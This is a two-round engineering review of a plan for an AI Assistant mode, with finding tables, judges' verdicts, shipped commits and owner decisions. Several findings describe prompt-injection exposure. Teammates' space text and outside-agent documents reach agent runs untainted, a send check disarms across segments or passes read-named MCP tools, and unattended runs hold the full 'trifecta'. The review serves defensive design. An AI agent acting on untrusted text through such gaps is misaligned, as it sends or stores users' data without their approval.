| JD-26 | low | 8.3 names Phase 2 columns 11.7 never defines | 8.3 lines 4259-4273; 10.8 line 6711. | modified |
| JD-27 | low | 8.4 promises hash chaining 12.11 defers; `ConnectionHealth` re-key not diffed; push keys already nullable | 8.4 lines 4291, 4296; 12.6.1 line 12582; 12.6.3 prose 12714; 12.11 line 13274; 11.7.4 `ConnectionHealth` 10197-10212. | modified |
| JD-28 | low | 11.4.9 slices lag 11.7.4's value sets | 11.4.9 lines 8306, 8320, 8324 vs 11.7.4 lines 10097-10098, 10134, 10153. | as stated |
| JD-29 | low | `InboundEvent.instanceId` FK and `AccountDeletion` retention stated two ways | 8.1 line 4068; 8.3 line 4259; 11.7.3 line 9975; 8.8 lines 4403, 4410; 11.7 line 9721. | modified |
| JD-30 | low | The phase that drops `McpServer` and `telegramChatId` is stated three ways | 8.6 line 4325; 11.5.9 line 8784; 11.7.3 lines 9877, 10000; 12.11 line 13276. | as stated |
| JD-31 | low | Migration baseline is stale by nine migrations | 8.2 lines 4099-4111; 8.1 line 4066; 11.7.1 line 9725; 12.6.1 line 12575. | modified |
| JD-33 | low | A raw-SQL-only migration needs `--create-only` | 10.8 line 6050; 8.2 migration 2 row line 4119. | modified |
| JD-34 | low | 1:1 rule broken by two Phase 3 models; the old v1 script would double-wrap v2 ciphertext | 8.1 line 4068; 12.6.4 lines 12719-12722, 12806-12809; WP15 lines 5708-5721. | modified |
| JD-35 | low | Owner's-asks table states "Signal has no bot API" as fact | line 76; also 893; vs 1496. | as stated |
| JD-36 | low | Signal's terms also bar automated account creation | 1497, 13349, 13412-13414. | as stated |
| JD-37 | low | Stale WhatsApp UNVERIFIED markers in 5.2.12 | 1489-1490 vs 8692-8693. | as stated |
| JD-38 | low | Graph Outlook subscription lifetime is on Microsoft's page | 13447. | as stated |
| JD-39 | low | "Resend keeps mail if the webhook is down" is not on the cited page | 1469. | as stated |
| JD-40 | low | Apple 4.8 likely applies to the store build | 5.2.10 line 1454; N4 line 12100; 1526. | modified |
| JD-41 | low | §4.7's "directly or indirectly" leaves the hosted operator a residual risk | 281, 339 (also 1201, 1483). | as stated |
| JD-43 | low | O1 cites the policy without the AI clause | 3243, 9097, 13354, 13908. | as stated |
| JD-44 | low | Main already sends HydraDB's documented nested filter | 5.4.15 line 2575. | as stated |
| JD-6 | low | "One browser session per instance" is not enforced while a task is parked | 12.3.9 line 11350; 12.3.10 line 11387; WP50 index lines 9547, 10569; 12.3.5 step 2 (submit hold, 5 min); 12.3.6 (takeover idle 10 min). | as stated |
| JD-7 | low | `persist: false` task sessions can leave a stale login on sites that rotate tokens | 12.3.1 BA5 line 11201; 12.3.14 table lines 11654-11670. | modified |
| JD-8 | low | Browserbase Free-plan limits are not reflected in the session parameters | 12.3.2 lines 11219, 11227; 12.3.3 line 11238; BA15 line 11211; WP60 interface lines 11484-11491. | modified |
| JD-9 | low | Stagehand's `v3-latest` line takes zod 3 as a peer; the plan frames v4 as the only choice | BA2 line 11198; BA17 line 11213; 12.3.14 line 11663; Q40 line 13284. | modified |
| JE-10 | low | 5.3.8 names only Radar's QStash tick; production runs Radar from two Vercel crons | 5.3.8 table row line 1815 | modified |
| JE-11 | low | The knowledge timer stays beside the unified tick without saying so | T10 (8001), tick table (8169-8183), WP16 (5730) | modified |
| JE-12 | low | `vacation_auto_off` is registered as a tick step but missing from the tick table | WP29 lines 7898, 7932; tick table 8169-8183 | as stated |
| JE-13 | low | Executor contract vs Radar's protocol (claim, `sendingAt`, reset) | 7.7 lines 3622 (claim), 3627 (mark), 3639 (reset); 5.5 line 2941; WP16 line 5740; WP21 line 5918 | modified |
| JE-15 | low | The "segment handoffs that fail" SLI has no named counter | 7.12 SLO row (3910); 7.10 status script (3832); 7.11 metrics (3881) | modified |
| JE-16 | low | Brief lateness needs the due time the claim erases | 7.12 rows (3907-3908); 7.10 (3832); worker-scaling trigger (1885) | modified |
| JE-19 | low | `*.pg.test.ts` would run under the default `pnpm test` | 7.14 (3965); WP13 (5675-5677); DoD (7132) | modified |
| JE-20 | low | The Sources lock is not renewed at checkpoint writes | 7.8 lock table (3703) | as stated |
| JE-21 | low | The `maxRetries` inventory is stale | 7.5 line 3538 | as stated |
| JE-22 | low | A brief segment holds two fenced claims with no stated order | 7.8 M1 (3714); 5.2 (1220); WP10 `prepareBriefRun` steps 3 and 5 (5541, 5543) | modified |
| JE-28 | low | Direct `google` and `microsoft` providers have no `ProviderKind` value and no route target | 5.5.2 (2677); 11.6 `IntegrationProviderKind` (9421, 9800); `IntegrationRoute` (9435-9439); 13.6.3 (13434); WP92 (13661); 13.9 (13703-13755) | as stated |
| JE-5 | low | T20's worker gate covers three task entry points; at least five more create tasks | T20 line 8011; follow-up entries 8216-8221; AC34.7 | as stated |
| JE-6 | low | Phase 2 on a deployment that never has the worker | 11.10 preconditions (10825) | modified |
| JE-7 | low | The real-time event route has no stated branch for a stale heartbeat | 12.4.2 (11722-11737), AC66.6 (11931), 12.9 (13168), 12 intro (10971), AE6 (11701) | modified |
| JE-8 | low | The tombstone's final purge waits for the next daily sweep on Hobby | WP9 line 5493; WP11 lines 5582, 5617 | as stated |
| JE-9 | low | Busy-thread brief: three rules in three places | 5.3.8 line 1874; WP10 line 5553; 10.10 line 6939 | modified |
| JB-14 | info | `requestDraft.ts` is an indirect `prepareAgentRun` caller | WP2 l.5135. | modified |
| JB-15 | info | US-1 is partly shipped but not marked | US-1 l.4697-4703. | as stated |
| JB-18 | info | The Telegram polling UNVERIFIED is settled | WP19 l.5861. | as stated |
| JB-9 | info | `live-proof.test.ts` already measures two "Unmeasured" HydraDB rows when it is run | 5.4.15 table rows 1, 6 and 8 (l.2564, l.2569, l.2571); l.2560. | modified |
| JC-36 | info | Resend's idempotency contract is documented; the UNVERIFIED note can go, with a 24 h limit | Replies (8660); C3 (8541). | modified |
| JC-46 | info | The task-thread link is stored twice; the `TaskEvent` key dedupes tool calls only | 9882 (`Conversation.taskId @unique`), 10034 (`Task.conversationId @unique`), 10111 (`@@unique([runId, toolCallId, type])`). | as stated |
| JD-42 | info | Twilio's default opt-out keywords include REVOKE and OPTOUT; HELP/INFO are not defaults | 13426. | modified |
| JE-30 | info | The iOS action-tap UNVERIFIED can be narrowed with Expo's matrix | 12.5.3 line 12146; seal-key note 12143 | modified |

## Where judges disagreed, and what the plan now says

When two judges gave different fixes for the same text, the cluster owner's verdict won unless the plan's own principles pointed the other way. The plan text follows the "Applied" column.

| Topic | One verdict | Other verdict | Applied |
|---|---|---|---|
| `AccountDeletion` rows after a deletion | JC-20: pruned 30 days after `done`, as 11.7 said | JD-29: kept, content-free | Kept. 8.1 says bookkeeping rows must outlive what they delete, and the row holds no content. 6.7, 8.8, 11.6.6 and 11.7 now agree. |
| Task checkpoints and result summaries | JC-11: encrypt the summary as `resultSummaryEnc`, never null the checkpoint | JD-1: summary plaintext, at most 4,000 characters; checkpoint at most 12,000 characters and nulled when the task ends | JD-1, the storage-rule owner. The checkpoint duplicates tool output the task thread keeps, so nulling it loses nothing the user owns (Q17). |
| Bubble wrap's Send while the worker heartbeat is stale | JB-17: disable the button | JE-2: refuse only when the queue or sends are off; otherwise queue with "Sending is paused" and expire per AC21.7 | JE-2, the timer-cluster owner. It matches AC19 and AC21.7. |
| The worker's knowledge timer | JC-31: make it a step of the unified tick | JE-11: keep it as its own timer under the `worker:timer` lease | JE-11. It matches D20 and WP16. |
| Brief `CronRun.resultText` | JB-7: store a content-free result for brief runs | JD-1: keep it, three readers depend on it | JD-1. WP10 now states that `resultText` keeps the first 500 characters of every cron reply. |
| Calendar duplicate fingerprint | JC-3 and JE-18 gave different formulas | | One formula: creates and holds use `sha256(operation + calendarId + previewHash)`; updates, RSVPs and cancels use `targetRef`. `calendarClientId` is never part of it. |

The editor who applied the fixes also settled four points no judge covered:

- **Row numbering.** The new Phase 1 table-A row for the Bot Office reads is A25b, because A26 already exists in 11.8's table Q.
- **Who the smoke break's gate covers.** The Assistant gate and kill switches stop the smoke break only for Assistant users. Everyone else is covered by `SMOKE_BREAK_ENABLED` and the 9.1 items, so the Phase 1 gate does not silently remove the feature from users who never enabled Assistant mode.
- **Missing columns.** `CronRun.dueAt`, which WP10 needs, is now in 10.8's migration 1. `AssistantSettings.browserAllowedDomains`, which the egress rule's Settings allow-list needs, is now in 11.7.3.
- **Missing limiter row.** WP0's limiter table gains `office.runSmokeBreakNow`.

## Rejected findings

| Verdict | Reviewer finding | Why it was rejected |
|---|---|---|
| JB-11 | "What I know" means two different pages here and in `docs/knowledge-sync-plan.md` K2 | Already handled: 14.4 records the name clash as an owner call and states that this plan's D13 rule wins. Editing the sibling plan is out of scope. |
| JB-25 | 10.10 lists fail-closed Redis claims and counted orphans as if they existed | Both are target design labelled with their work package (WP0), not claims about `main`. |
| JB-26 | Postgres enums where the repo uses strings | Already decided in 8.1 and 8.7, with a dedicated migration for added values. |
| JC-37 | `InboundEvent.payloadEnc` slipped in as a new Neon copy of channel text | Already declared in the retention and encryption inventories as a transient copy nulled once the `Message` row exists. The timer part is covered by the worker rule. |
| JD-45 | The `better-auth` takeover advisory is left to Phase 3 | The plan fixes it in Phase 0 in code, in every configuration (9.1). Upgrading the library earlier is already an open owner option. |
| JE-17 | The 7-day retryable streak has no Phase 1 mechanism | WP9 specifies it on existing `CronRun` rows and an existing index. |
| JE-23 | The connection-status poll has no cadence | WP34 sets it: once an hour for each instance with an unhealthy row. |
| JE-29 | The push-permission rule cites the wrong App Store guideline | Guideline 5.1.2(i) contains the sentence word for word. |

Sub-points rejected inside accepted findings:

- **The smoke-break email's HTML breaks layer 6 of 6.2 (JA-1).** Layer 6 is about drafts carrying hidden text. The smoke-break template is written in code and escapes every model field, so it cannot carry hidden text, an image or a link target.
- **A cron retry after an unknown outcome resends the smoke-break email (JA-1, JB-5).** No retry exists. A second email needs a kill between the send and the finalize, then a stale-lock rerun, so the fix is a per-day once-guard, not the outbox ledger.
- **The smoke break should become a fourth consumer of the outbox protocol (JA-1).** A self-addressed nightly digest needs a once-guard, not a ledger row per send.
- **5.1.3 and 5.3.8 call the daily sweep the only cron (JA-12).** The text does not say that; 3.10 lists all four Vercel crons.
- **The smoke break needs a D36 deletion-list entry (JA-5).** Instance deletion already cascades its rows and drops the collection.
- **Null task checkpoints at `done` (JC-11).** That would contradict the owner's keep-forever answer (Q17); the fix caps and encrypts them instead.
- **Cap refusals starve other tenants (JC-28).** Overstated: claims take milliseconds. The churn is real and is fixed.
- **Browserbase's Free plan cannot run the login flow (JD-8).** Overstated: a login holds its connection and fits in 15 minutes. What the Free plan loses is keep-alive across a submit hold and long takeovers.
- **Send browser task summaries to HydraDB instead of Neon (JD-1).** Rejected: browser runs may not write memory or turn documents (E3).
- **Several line-drift claims (JB-2).** `whatsapp-link.ts`, `run-segments.ts`, `ci.yml`, `shareAccountToSlack.ts` and `shareBrief.ts` have not changed since the plan's base.

## What `main` already ships against the plan

The plan was written against `39ec1b6` and touched up for `bb9c90c`'s thread reads. This table covers every commit after `39ec1b6` and the plan items it affects, then the earlier items the plan already marked done, which the reviewers re-verified.

### Commits after the plan's base

| Commit(s) | What shipped | Plan items affected | Status against the plan | Evidence on `main` |
|---|---|---|---|---|
| `564abb8` | Brief mail sorted into needs you / can wait, rules first and the user's model for the rest after a per-model consent; `MAIL_SAMPLE` 25; a labelled eval set | D14, D38, 3.2, 10.1 item 2, AC7.3, AC7.9, AC7.10, WP4, WP10, 10.8, 11.4 inbox triage | Partly built, differently: D38's deterministic prefilter became rules plus a model; a second consent pair exists; "no model call" and "at most 10" are false | `src/server/assistant/brief/triage.ts:64-108`, `sort-mail.ts:45-96`, `sorting-consent.ts:31-94`, `get-brief.ts:31`, `:38-80`; `prisma/schema.prisma:208-209`; `evals/triage/` |
| `0f9097f`, `9be09a2`, `5e2fdb8`, `57d8c89`, `6c1dd2a` | Bot Office: a live floor of every agent, a "waiting on you" inbox, a Grok Bot push feed with per-user `office_` bearer tokens, `office_bot` HydraDB documents | 5.3.14 surfacing, WP12, WP25, 11.4.8, WP37, WP75; RLS (WP14, 8.2.3, 11.7.6); deletion (6.7, WP53); tombstone and HydraDB targets (WP11, WP17, 11.6.5); taint sources | Built elsewhere: the plan's surfacing work should build on it; its tables, writers and ingress were missing from every data-plane list | `src/server/office/app-bots.ts:112-118`, `load-office.ts:65-157`, `hydra-mirror.ts:28-34`, `:86-117`; `src/app/api/office/feed/route.ts:12-55`; `prisma/schema.prisma:1382-1403` |
| `70524d0`, `c20b27d`, `3b0fb01`, `cae05f4` | Smoke break: a nightly house-model session over memory, knowledge and Radar; `office_smoke_break` rows; `smoke_*` HydraDB documents; a Telegram line; a morning email as the user | 3.7, 4.2, D4, D6, D14, D24, 5.1.6, 6.2, 6.6, 6.9, 9.1, 9.4, 10.3 KPI, table K, 13.10, Appendix B | Contradicts "no send path", "unattended runs get no outward tools" and "auxiliary calls follow the chat model"; adds a third `CronJob.kind` | `src/server/office/smoke-break/send-email.ts:27-38`, `run.ts:57-61`, `:321-366`, `job.ts:12-15`, `context.ts:109-190`, `roster.ts:11-39`; `src/server/office/load-office.ts:31-45`, `:203-204`; `prisma/schema.prisma:202-203` |
| `74e2033`, `0488417`, `0609cfa`, `f3a044a`, `4b23df7`, `067e0f3`, `3dfce4d`, `43c10ed` | Radar: a growable, table-owned competitor list, categories, agent competitor tools, per-competitor roster runs, account marks | D35, 3.10, 4.1, 6.12, WP20, 11.6.6 deletion | Built: "hardcoded competitors" and "five tools" stale; the open-source scrub is smaller; account deletion must anonymise eleven actor columns, not two | `src/server/radar/competitors.ts`, `categories.ts`, `marks.ts`; `config.ts:36` (seed only); `agent/tools/index.ts:77-104` |
| `bb9c90c` | The Assistant thread reads memory, the Bot Office, smoke-break ideas and, for Radar users, Radar's read tools | Memo (already right), 3.7 table (already right), 3.2, 5.1.5, 5.3.8, WP5, table A row A25, D6, 6.2, table P | Built: A25 said Radar tools are not loaded in the thread; the new reads had no row, no taint and no untrusted framing | `src/server/api/routers/trustclaw/agent/setup.ts:586-591`; `agent/tools/index.ts:44-51`, `:93-104` |

### Items the plan already marked done or correctly open

| Plan item | Plan lines | Status at `bb9c90c` | Evidence |
|---|---|---|---|
| Segment budgets 200 s / 255 s / 100 steps / 30 segments | glossary, D18, 5.3.4, 7.8 | Correct | `agent/run-segments.ts:15-20` |
| Run claims and fenced handoffs | D7, 7.8 | Correct | `agent/run-registry.ts:13`, `:29-49`, `:55-70` |
| Cron lock re-stamped at each handoff; unfinished chains count toward auto-pause | 9.1 "already done" | Correct | `src/server/cron/run-single-job.ts:182`, `:571-583` |
| WhatsApp previews off; no development bypass on the `/continue` routes | 9.1 "already done" | Correct | `src/server/clients/whatsapp.ts:144`; `src/app/api/chat/continue/route.ts:51-60` |
| Radar's publish protocol (claim, `sendingAt`, confirm or release, `unknown` never resent) | D15, 5.5.5, 7.7 | Correct; the plan's executor matches it once the reset clears the claim token, as WP16 already says | `src/server/radar/actions.ts:414-424`, `:466-469`, `:505-509`, `:531-535` |
| Daily brief job, 14:00 UTC sweep on Hobby, `exactTiming` only with QStash | D38, 5.3.8 | Correct | `src/server/assistant/brief/schedule.ts:17`, `:79`; `vercel.json` |
| Worker's hourly knowledge sweep, no lease, no gate | D20 | Correct | `src/workers/agent/index.ts:52-84` |
| Phase 0 items (WP0, WP3) and the eleven live risks of 4.2 | 4.2, 9.1, WP0, WP3 | All still open; estimates stand | `src/server/auth.ts:299-312`, `:393-412`; `agent/tools/schedule.ts`; `src/app/api/voice-turn/route.ts:44-75`; `src/clients/trpc/react.tsx:53-57`; `src/server/clients/hydradb.ts:295`, `:359`, `:412` |
| The ten guards of 9.4 | 9.4 | All still open | `run-single-job.ts:250-256` (no gate); `setup.ts:559-564`; `src/app/api/chat/route.ts:227` (only claim caller) |
| Appendix B findings 1-34 | Appendix B | All still open as described | Re-verified one by one by the security reviewer |
| US-1 (the gate hides the Assistant from others) | 10.6 | Partly built, now marked | `src/server/api/routers/assistant/assistant-procedure.ts:8-12`; `src/app/(authenticated)/dashboard/assistant/page.tsx:14` |
| HydraDB nested metadata filter | 5.4.15 | Already used by `main`; the "deprecated bare form" row was wrong | `src/server/clients/hydradb.ts:305-311` |
| Two "unmeasured" HydraDB rows | 5.4.15 | Measured by `live-proof.test.ts` when it runs | `src/server/assistant/memory/live-proof.test.ts:13-16`, `:90-102` |
| Telegram polling with a webhook set | WP19 | Settled: `getUpdates` fails while a webhook is set | Telegram Bot API reference |

## How the review was run

- **Reviewers (18).** Thirteen read one section range each against the code. Five read across the plan with one lens each: reconciliation of the front matter and sections 0-4, 9 and 14; security and privacy; reliability; data model against `prisma/schema.prisma`; feasibility of external claims, with every cited URL re-fetched.
- **Judges (5).** Each judge re-opened the plan lines, the code and the URLs behind every finding, then accepted, accepted with changes, or rejected it with evidence. Findings that several reviewers raised were merged into one canonical verdict per cluster, owned by one judge: the smoke break, the thread's tool set, brief triage, line drift, the Bot Office, the third `CronJob.kind`, the storage rule, `web_read` egress, and timers on a deployment without the worker.
- **Fixes.** Eleven editors turned the accepted fixes into 675 exact text edits, one plan region each, and the lead added 13 more to settle the cross-region points below. Each edit was applied by script only if its anchor text occurred exactly once in the plan and no two edits overlapped.
- **Consistency check after the edits.** No section heading is duplicated or renumbered. Every `D`, `WP`, `Q`, `O`, table-row and Appendix B number the plan cites is defined. Every table row has its header's cell count. No reviewer or judge id, `TODO` or review marker is left in the plan.

---

# Round 2 (2026-11-03): reconciliation with `main` at `485cbf6`

The plan is now v3.2. Round 2 checked v3.1 against the 23 commits that landed on `main` after `bb9c90c`, up to `485cbf6`. Five reviewers covered:

- runtime, scheduling and QStash;
- Spaces;
- memory ingest and memory by default;
- the SDR tasks;
- a re-check of everything round 1 added.

Two judges then re-checked each finding against the code and turned conflicts with the owner's recorded answers into owner questions. Their fixes are applied to the plan in the same PR. Plan line numbers in this section refer to v3.1; code citations are at `485cbf6`.

`main` had also gained a copy of the plan: commit `c1a0763` added the v3 text as `docs/assistant-mode-plan.md`, byte-identical to this branch's `3ffe9a4`. The PR branch now merges `main` and keeps v3.2, so the PR merges cleanly and replaces that copy.

## Round 2 verdict

Two commits landed after `485cbf6` while round 2 ran and are not reconciled here. `f4264e0` (#26) keeps MCP tool results across turns and segment handoffs, which widens finding 38: replayed MCP output now outlives the segment-scoped send check too. `7833311` changes only the SDR's daily ramp.

The plan's design still holds. The facts under it moved in five places.

1. **QStash is live in production (high).** Since 2026-10-30, QStash fires every job at its minute and carries every chat, cron and Telegram segment handoff (`147d95d`). The plan said "production has no QStash" in about 20 places; all are corrected.
   - QStash is now a dependency on Vercel, not an option. Vercel ends a chain of direct self-calls with a 508 after about five segments, so long runs need QStash or the worker. Q50, WP75 and D18 keep QStash on Vercel.
   - The daily backstop (O7) and the worker-only send executor (O8) become owner choices.
   - QStash also brings live hazards, listed as 4.2 item 13: the forwarded `CRON_SECRET`, silent publish fallbacks, claims by id alone, and fires that bypass each account's queue. Fixes are in 9.1 and WP3.
2. **A Phase 0 item would have broken production (high).** Item 0.11 made the Telegram and WhatsApp continuation claims fail closed without Redis. Production has no usable Redis, so every Telegram and WhatsApp chain would have ended at its first handoff. The claim now moves to a one-time row in Postgres, with Redis as a fast path, and a working app Redis is O9.
3. **The plan's M1 rollout would stop the owner's live SDR (high, owner decision).** The SDR's scheduled tasks enrol first-contact prospects in Monaco and update Linear through MCP, with "Thomas approves nothing". Turning on Assistant mode for the owner removes MCP from those runs, and floor 3 asks for every first contact, so the plan as written stops the SDR, and a blocked run would still be recorded as succeeded. Both "floors in every mode" and "approves nothing" are the owner's answers, so the plan records the conflict (O10) and does not choose. It also records that unattended runs hold all three legs of the trifecta through MCP (4.2 item 16, Appendix B finding 42), and that a sequencer tool's recipients are invisible to floor 3.
4. **Spaces and outside agents bring other people's text into a user's runs (high).** The plan had no taint source for either:
   - `space_search` returns teammates' text;
   - `gb_*` documents are outside-agent items pushed with an agent pass.

   Both are now taint sources (D6, table P, table A row A25c). The shipped send check becomes the interim gate for space reads, as the thread guard is for the thread. It needs Phase 0 fixes because it disarms in the next segment and the next turn, and it classifies tools by name (finding 38). What it becomes from M2 is O12.
5. **Two more unattended sends and a new credential (high).**
   - Each space's smoke break emails every member from that member's own Gmail. Members are on by default, and any member can start a night (finding 43). This extends O5 and O6.
   - Agent passes replaced the feed token. No deletion path revokes them, and the memory route they authorize has no limiter (finding 36, 4.2 item 14). About 15 v3.1 sentences about the feed token are corrected.

The rest is medium and low. It covers:

- Spaces tables missing from row-level security and deletion;
- "don't save this" not persisted, so the flush, compaction and memory v2 extraction store it anyway;
- the recall retry and `failed` signal;
- stale facts about the smoke break refactor and a fourth `CronJob.kind` (`office_space_smoke_break`);
- shipped items the plan still listed as open: the DB stop marker, `output-error` persistence and Radar lease recovery.

## Round 2 counts

74 findings from 5 reviewers became 59 verdict entries.

| Outcome | High | Medium | Low | Info | Total |
|---|---|---|---|---|---|
| Accepted (as stated or modified) | 15 | 19 | 11 | 0 | 45 |
| Owner decision | 1 | 6 | 1 | 0 | 8 |
| Rejected | | | | 1 | 1, plus one proposed Appendix B row |
| Pointers to the other judge's cluster | | | | | 5 |

The plan gains eight Appendix B findings (36-43), four live risks in 4.2 (items 13-16), seven new owner questions (O8-O14) and four changed or extended ones (O3, O5, O6, O7).

## Decisions only Thomas can make, after round 2

This list replaces the round-1 list above for anything still open. The first three concern code running in production today; O10 has since been answered.

1. **O10, the SDR and the floors: answered on 2026-11-03.** The SDR becomes its own build, like Radar: a command center with its own runner, crons, fixed Monaco and Linear tools, and keys. It sits behind its own access check and flag, and its runs are not Assistant runs. It keeps "approves nothing" inside code-enforced caps, a ledger and a kill switch. Your Assistant keeps the floors with no exception. The plan records this in a new 14.2b, with what the build must hold to, and it ships before M1 step 4.
2. **O5, extended: the smoke breaks' emails.** Round 1's question now also covers each space's night, which sends from every member's Gmail and can be started by any member. Recommended: a verified own address only, the email opt-in at join, and only the scheduled job and the space owner start a night.
3. **O6, extended: the smoke breaks' models.** It now also covers whose consent covers other members' content on the house models and the space owner's Claude key. Recommended: only voices every current member consented to.
4. **O7, changed: backstops and QStash.** Should the Assistant's one-shots (the deletion purge, the brief's busy defer) run on QStash, and which Upstash plan does production use? Recommended: yes, with the daily sweep as backstop, plus a publish-failure counter and an alert in M1.
5. **O8: where M2's send executor runs.** Recommended: keep D15, so only the worker sends, even where QStash could deliver a delayed send.
6. **O9: app Redis in production.** Recommended: claims and dedupe move to Postgres regardless; provision a working Redis before M1 for limiters, the bootstrap scratch and stream resume.
7. **O11: full send and the user's own scheduled tasks.** 5.1.7 says full send sends them; 5.5.3 and 6.2 say they only propose. Which holds?
8. **O12: space reads and the send modes.** Recommended: a space read stays a hold on every write in every mode, released only by a previewed confirm matched in code.
9. **O13: Phase 4 teams and the shipped Spaces.** Recommended: teams extend Spaces, and the rules are decided one by one.
10. **O14: delegation and shared assistants.** Can they coexist with the Spaces panel's "a bot always belongs to its owner"? Neutral.
11. **O3, extended.** Whose HydraDB account holds a space's collection once accounts are per user? Recommended: the space owner's.

Two points are relayed rather than plan decisions:

- Check which mailboxes the Monaco campaign "Thomas Email Daily" rotates. The SDR docs and their commit disagree.
- Decide whether to remove the root-level SDR review notes and the v3 plan copy from `main` now, rather than only from the squashed public tree. They name third parties.

## What `main` shipped after `bb9c90c`, against the plan

| Commit(s) | What shipped | Plan items affected | Status against the plan |
|---|---|---|---|
| `40c06de`, `147d95d`, `af8ac8c`, `b46b0a2`, `485cbf6` | QStash in production: regional endpoint, segment handoffs through QStash, raw destinations, deduplication ids, next fire kept after a manual run | Memo, D18, D20, D25, 3.5, 3.8, 5.1.3, 5.3.8, 7.1, 7.5, 7.8 table T, 9.x, 10.12, Q50, WP3, WP75, O7, 14.4, 15; 6.1, 6.4, 6.6; Appendix B 17, 25, 30 | Contradicted "no QStash in production"; QStash is now required on Vercel; corrected |
| `d04bbb9` | Long runs finish, `output-error` persistence, per-account cron queue with a 23-hour lookahead, Radar lease recovery | 3.1, 4.1, 7.1, 7.5, 9.1, 5.3.8, WP10 | Partly built; QStash fires bypass the queue; marked and fixed |
| `ce4b1d5` | Stop through a DB stop marker without Redis | 3.1 | Built; corrected |
| `e6df571`, `2e517a6` | Scheduled runs load only their own turns | WP10, 3.1 | Partly built; the history window starts at the run's first row |
| `d12bb83`, `087c378` | Spaces: shared HydraDB collections per team, invites, seats, `space_search`, the send check, the space smoke break, agent passes | D4, D6, D34, D36, D40, table A, table P, 8.1, 8.2.3, 6.4, 6.7, WP0, WP11, WP14, 11.6.5, 11.6.6, 13.6.6, WP96, WP97, O3, O5, O6, Appendix B | New and unplanned; folded in as taint, interim gate, RLS, deletion and owner questions O12-O14 |
| `fea0124`, `705dd4d` | Outside-agent memory ingest (`POST /api/office/memory`, `gb_*` documents) and a backfill script | D6, 5.4.7, 9.4 item 6, WP0 limiter, WP11, 11.6.5, 11.6.6, WP20 | New; tainted, limited, given a content-free id ledger for delete and export |
| `f47bcbb` | Every run uses HydraDB memory unless the user opts out; recall retry and `failed` | 5.1.7, 5.4.5-5.4.7, WP3, WP5b, WP7 | New; the opt-out is persisted on the message, and recall models the retry |
| `b67d968`, `a040233`, `170f0ed`, `12e2ee4`, `01ce285`, `dd50abe`, `5769293` | The SDR as scheduled tasks with MCP (docs only in the repo; the tasks live in production `CronJob` rows) | D4, D22, D29, 5.1.7, 5.5.3, 5.5.4, 6.2, 9.4 item 3, WP5a, 10.12, WP0 0.6, 4.2, 3.7 | Conflicts with the floors and the plan's rollout; recorded as O10 and O11 |
| `c1a0763` | SDR review notes at the repo root and a v3 copy of this plan | 6.8, 6.12, WP20 | The scrub list now names them; this PR supersedes the plan copy |
| `31294a5` | Docs on run driving and queues | none | No change |

## Round 2 findings

Every accepted finding is fixed in the plan. Owner decisions are recorded in 14.3 and pointed to from the sections they affect. Plan locations are lines of v3.1.


### Accepted (45)

| Verdict | Severity | Finding | Plan location (v3.1) |
|---|---|---|---|
| JR2A-1 | high | QStash is live in production; the canonical corrected statements | memo 13, 18; section 2 table 205, 213; 3 intro 389; 3.5 576; 3.10 832; 4.1 905; D20 117; 5.1 1045; 5.3 1545; 5.4.2 2135; 7.1 3441; 7.8 3785 and table T rows 1, 2, 5, 17, 18 (3791-3808); 10 intro 4630; WP11 5658; 10.12 … |
| JR2A-18 | high | RLS has no group for `office_agent_pass`; the Spaces tables follow JR2B-15 | 8.2.3 4255; WP14 5769; migration 2 SQL 6640-6646. |
| JR2A-19 | high | The space smoke break: a send from every member's Gmail, on by default, startable by any member, on the owner's keys | memo 31; 4.2 item 12 983; O5, O6 14063-14064; 9.1 4509, 4519; 9.4 items 1 and 9 4576, 4584; WP0 limiter table 5073; 6.6 3260; 6.9 3351; table K 3847, 3853, 3857, 6998, 7003; Appendix B 35. |
| JR2A-2 | high | On Vercel a long run needs QStash or the worker; QStash is a dependency, not an option | D18 115; 5.1.3 1094; 5.3.8 1840, 1848; 5.3 step 5 1974; 7.8 mechanism table 3787; 7.16 4075; 9.1 4534; AC "M1 without a worker" 2059; 12 11184; 13 13425; Q50 13441. |
| JR2A-4 | high | Phase 0's fail-closed Redis claims would end every Telegram and WhatsApp chain on production, which has no usable Redis | WP3 0.11 5108; AC0.9 4755; 9.1 4521; 4.0 table 1429; 5.3 table 1588; 7.8 3723; table I 6964; 10.10 7067. |
| JR2B-1 | high | Space content is not a taint source anywhere in the plan, and `space_search` has no tool-policy row | D6 (line 103); 10.9 table A, A21 (6839) and A25b (6844); 11.8 table P (10851); WP5 profile table (5315) and `gateToolSet` (5344); 3.2 (477); 5.1 table (1135); 3.x tool table (717). |
| JR2B-10 | high | Indirect sends: floor 3 and per-tool classes cannot see a sequencer's recipients | 5.5.4 special cases (2896-2898); 11.6.3 class table (9256). |
| JR2B-11 | high | A live unattended run holds all three legs of the trifecta through MCP; 3.7, 4.2 and the memo omit it | memo (31); 3.7 (732, 734); 4.2 (968-983); 9.1 MCP item (4520). |
| JR2B-15 | high | RLS: the Spaces tables are in no policy group, and tenant policies would break Spaces' cross-member reads | 8.2.3 (4252-4259); migration 2 (6615-6616). |
| JR2B-16 | high | Deletion leaves the user's space content, seats and memberships; the feed keeps mirroring into spaces; the writer lists miss Spaces and the memory route | 6.7 (3310-3317); WP11 tombstone (5658); 11.6.6 steps (9367-9377); D36 (133). |
| JR2B-17 | high | The space smoke break is a second unattended send, from each member's own Gmail, started by any member, past the owner's off switch | memo (31); 4.2 item 12 (983); 9.1 smoke-break item (4519); WP0 limiter table (5073); O5 and O6 (14063-14064). |
| JR2B-2 | high | Outside-agent `gb_*` documents are unclassified, untainted and unframed | D6 (103); 5.4.7 hit table (2408-2417); 9.4 item 6 (4581); 9.1 framing (4517); WP3 framing (5234); 5.4.2 (2119). |
| JR2B-25 | high | "Don't save this" holds for one request, but nothing records it, so the flush, compaction and v2 extraction store it anyway | 5.4.5 directive rule (2212); 5.4.6 (2261, 2269, 2280); 10.8 migration 1 (6240); 9.1. |
| JR2B-3 | high | The send check disarms in the next segment and the next turn while the space text stays in context, and the turn mirror and compaction launder it | D6 rationale (103); 9.1 (no Spaces item); D4 (101). |
| JR2B-4 | high | The send check classifies by tool name, so read-named MCP tools pass and an execute batch with no recognised slug runs | D4 (101): "never by tool name"; 9.1 (no item). |
| JR2A-10 | medium | QStash fires bypass the per-account queue, and a queued job's history window takes in the previous job's turns | 4.1 960; 9.1 4534; 4.2 item 10 981. |
| JR2A-14 | medium | QStash is a silent single point of failure, and its plan tier is unknown | 7.1 3447; 15 (new row); O7. |
| JR2A-15 | medium | QStash handoffs made the 30-segment spend multiplier real | Appendix B 17; 4.2 item 3. |
